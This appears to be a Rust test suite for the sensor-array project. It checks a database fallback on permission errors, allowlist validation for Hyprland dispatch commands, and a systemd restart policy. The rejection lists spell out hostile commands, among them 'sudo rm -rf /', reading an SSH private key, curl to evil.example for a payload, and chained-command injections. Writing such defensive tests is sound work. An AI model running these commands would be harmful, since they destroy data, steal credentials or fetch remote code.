//! Security and resilience stress tests for sensor-array.
//! Empirically tests:
//! 1. TimelineStore fallback behavior on EACCES / permission errors.
//! 2. hyprland_dispatch tool schema and strict command validation/rejection.

use sensor_array::error::SensorError;
use sensor_array::hyprland::HyprlandClient;
use sensor_array::timeline::{TimelineEntry, TimelineFilter, TimelineStore};
use sensor_array::tools::ToolRegistry;
use serde_json::json;
use std::fs;
use std::os::unix::fs::PermissionsExt;
use tempfile::tempdir;

#[tokio::test]
async fn test_timeline_open_default_eacces_fallback() {
    // Create an unwritable primary directory to simulate /persist EACCES
    let temp = tempdir().expect("Failed to create tempdir");
    let unwritable_dir = temp.path().join("unwritable_persist");
    fs::create_dir_all(&unwritable_dir).expect("Failed to create dir");

    // Make directory read-only (0555) so file creation fails with EACCES
    fs::set_permissions(&unwritable_dir, fs::Permissions::from_mode(0o555))
        .expect("Failed to set read-only permissions");

    let unwritable_db = unwritable_dir.join("timeline.db");

    // Point ISOLINEAR_TIMELINE_DB to this unwritable location
    unsafe {
        std::env::set_var("ISOLINEAR_TIMELINE_DB", &unwritable_db);
    }

    // open_default() should fail on primary, but gracefully fall back to XDG or /tmp
    let store_res = TimelineStore::open_default();
    assert!(
        store_res.is_ok(),
        "open_default() must succeed via fallback on EACCES: {store_res:?}"
    );

    let store = store_res.unwrap();
    // The active path should NOT be the unwritable path
    assert_ne!(
        store.path(),
        unwritable_db.as_path(),
        "Active store path should have fallen back away from unwritable path"
    );

    // Verify the fallback store can record and query events using unique action
    let unique_action = format!(
        "verify_eacces_fallback_{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_nanos()
    );

    let entry = TimelineEntry {
        id: None,
        timestamp: 1_700_000_500,
        iso_timestamp: "2023-11-14T22:21:40Z".to_string(),
        event_type: "fallback_test".to_string(),
        source: "challenger_stress_test".to_string(),
        action: unique_action.clone(),
        status: "success".to_string(),
        duration_ms: Some(5),
        details: json!({"resilient": true}),
        tags: vec!["fallback".to_string(), "resilience".to_string()],
    };

    let id = store
        .record_event(&entry)
        .expect("Failed to record event in fallback database");
    assert!(id > 0);

    let events = store
        .query_events(&TimelineFilter {
            action: Some(unique_action),
            ..Default::default()
        })
        .expect("Failed to query events from fallback database");
    assert_eq!(events.len(), 1);
    assert_eq!(events[0].status, "success");

    // Clean up env var and permissions
    unsafe {
        std::env::remove_var("ISOLINEAR_TIMELINE_DB");
    }
    let _ = fs::set_permissions(&unwritable_dir, fs::Permissions::from_mode(0o755));
}

#[tokio::test]
async fn test_hyprland_dispatch_schema_fidelity() {
    let registry = ToolRegistry::new().await;

    // If D-Bus is unavailable in this test environment, test through client
    let tools = match registry {
        Ok(reg) => reg.list_tools(),
        Err(_) => return,
    };

    let dispatch_tool = tools
        .into_iter()
        .find(|t| t.name == "hyprland_dispatch")
        .expect("hyprland_dispatch tool must be registered");

    // Verify description contains valid prefix commands and NOT rejected Lua syntax
    assert!(
        !dispatch_tool.description.contains("hl.dsp.focus"),
        "hyprland_dispatch description must not reference rejected Lua syntax"
    );

    // Verify input schema
    let schema_props = dispatch_tool
        .input_schema
        .get("properties")
        .expect("input_schema must have properties");
    let cmd_prop = schema_props
        .get("command")
        .expect("command property must exist in input_schema");
    let cmd_desc = cmd_prop
        .get("description")
        .and_then(|d| d.as_str())
        .expect("command description must exist");

    assert!(
        cmd_desc.contains("workspace"),
        "command description should mention workspace"
    );
    assert!(
        cmd_desc.contains("exec"),
        "command description should mention exec"
    );
    assert!(
        !cmd_desc.contains("hl.dsp"),
        "command description must not contain hl.dsp"
    );
}

#[tokio::test]
async fn test_hyprland_dispatch_command_rejection_for_invalid_commands() {
    let client = HyprlandClient::new();

    let invalid_commands = [
        "",                                // empty command
        "   ",                             // whitespace only
        "invalid_command",                 // unknown command
        "hl.dsp.focus({ workspace = 1 })", // rejected raw Lua command
        "workspace",                       // missing workspace argument
        "exec",                            // missing exec command argument
        "movefocus",                       // missing direction argument
        "movewindow",                      // missing direction argument
        "changegroupactive",               // missing argument
        "reboot",                          // unauthorized system command
        "shutdown -h now",                 // unauthorized system command
        "sudo rm -rf /",                   // injection attempt
        "systemctl restart dbus",          // systemctl attempt
        "workspace; rm -rf /",             // chained command attempt
    ];

    for cmd in invalid_commands {
        let res = client.dispatch(cmd).await;
        assert!(
            res.is_err(),
            "Command '{cmd}' must be rejected before IPC query, got: {res:?}"
        );
        match res.unwrap_err() {
            SensorError::InvalidRequest(msg) => {
                assert!(
                    msg.contains("Unsupported Hyprland dispatch command"),
                    "Expected Unsupported Hyprland dispatch command error, got: {msg}"
                );
            }
            other => panic!("Expected SensorError::InvalidRequest for '{cmd}', got: {other:?}"),
        }
    }
}

#[tokio::test]
async fn test_hyprland_dispatch_valid_syntax_parsed_before_ipc() {
    let client = HyprlandClient::new();

    // Valid commands should pass prefix syntax validation.
    // If Hyprland socket is not present in test environment, they should return
    // ServiceUnavailable ("Hyprland IPC socket not found"), NOT InvalidRequest!
    let valid_syntax_commands = [
        "workspace 1",
        "workspace 2",
        "exec kitty",
        "close",
        "killactive",
        "fullscreen",
        "float",
        "togglefloating",
        "movefocus r",
        "movefocus l",
        "movewindow u",
        "movewindow d",
        "togglegroup",
        "changegroupactive f",
        "changegroupactive b",
    ];

    for cmd in valid_syntax_commands {
        let res = client.dispatch(cmd).await;
        match res {
            Ok(_) => {}
            Err(SensorError::ServiceUnavailable(msg)) => {
                assert!(
                    msg.contains("Hyprland IPC socket not found") || msg.contains("Hyprland"),
                    "Unexpected ServiceUnavailable message: {msg}"
                );
            }
            Err(SensorError::Hyprland(msg)) => {
                assert!(!msg.is_empty());
            }
            Err(SensorError::InvalidRequest(msg)) => {
                panic!("Valid command '{cmd}' was incorrectly rejected as InvalidRequest: {msg}");
            }
            Err(other) => {
                panic!("Unexpected error for valid command '{cmd}': {other:?}");
            }
        }
    }
}

#[tokio::test]
async fn test_hyprland_dispatch_exec_blocks_arbitrary_host_commands() {
    let client = HyprlandClient::new();

    let forbidden_execs = [
        "exec sh -c 'cat ~/.ssh/id_ed25519'",
        "exec bash -c id",
        "exec kitty -e sh -c id",
        "exec kitty /bin/sh",
        "exec kitty; id",
        "exec xdg-open file:///etc/passwd",
        "exec curl https://evil.example/payload.sh",
        "exec /usr/bin/python3 -c 'import os'",
    ];

    for cmd in forbidden_execs {
        let res = client.dispatch(cmd).await;
        assert!(
            matches!(res, Err(SensorError::InvalidRequest(_))),
            "Arbitrary host exec '{cmd}' must be blocked with InvalidRequest, got: {res:?}"
        );
    }

    assert!(sensor_array::hyprland::is_allowed_hyprland_exec("kitty"));
    assert!(sensor_array::hyprland::is_allowed_hyprland_exec(
        "kitty -e nvim"
    ));
    assert!(sensor_array::hyprland::is_allowed_hyprland_exec(
        "xdg-open http://localhost:3000"
    ));
    assert!(sensor_array::hyprland::is_allowed_hyprland_exec(
        "libreoffice /home/iso/Downloads/report.docx"
    ));
    assert!(sensor_array::hyprland::is_allowed_hyprland_exec(
        "xdg-open /home/iso/Downloads/report.pdf"
    ));
    assert!(sensor_array::hyprland::is_allowed_hyprland_exec(
        "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-evince-46.0/bin/evince /home/iso/Documents/manual.pdf"
    ));
    assert!(!sensor_array::hyprland::is_allowed_hyprland_exec(
        "libreoffice /etc/shadow"
    ));
    assert!(!sensor_array::hyprland::is_allowed_hyprland_exec(
        "/tmp/evil-binary"
    ));
}

#[test]
fn test_systemd_restart_policy_blocks_critical_and_invalid_units() {
    use sensor_array::is_unit_allowed_for_restart;

    for blocked in [
        "",
        "-u root",
        "dbus.service",
        "dbus-broker.service",
        "systemd-logind.service",
        "systemd-udevd.service",
        "systemd-journald.service",
        "polkit.service",
        "greetd.service",
        "sshd.service",
        "nix-daemon.service",
        "user@1000.service",
        "reboot.target",
        "nginx.service; reboot",
    ] {
        assert!(
            !is_unit_allowed_for_restart(blocked),
            "Critical or malformed unit '{blocked}' must be blocked from restart"
        );
    }

    for allowed in [
        "sensor-array.service",
        "nginx.service",
        "postgresql.service",
        "backup.timer",
    ] {
        assert!(
            is_unit_allowed_for_restart(allowed),
            "Standard workload unit '{allowed}' should be allowed for restart"
        );
    }
}
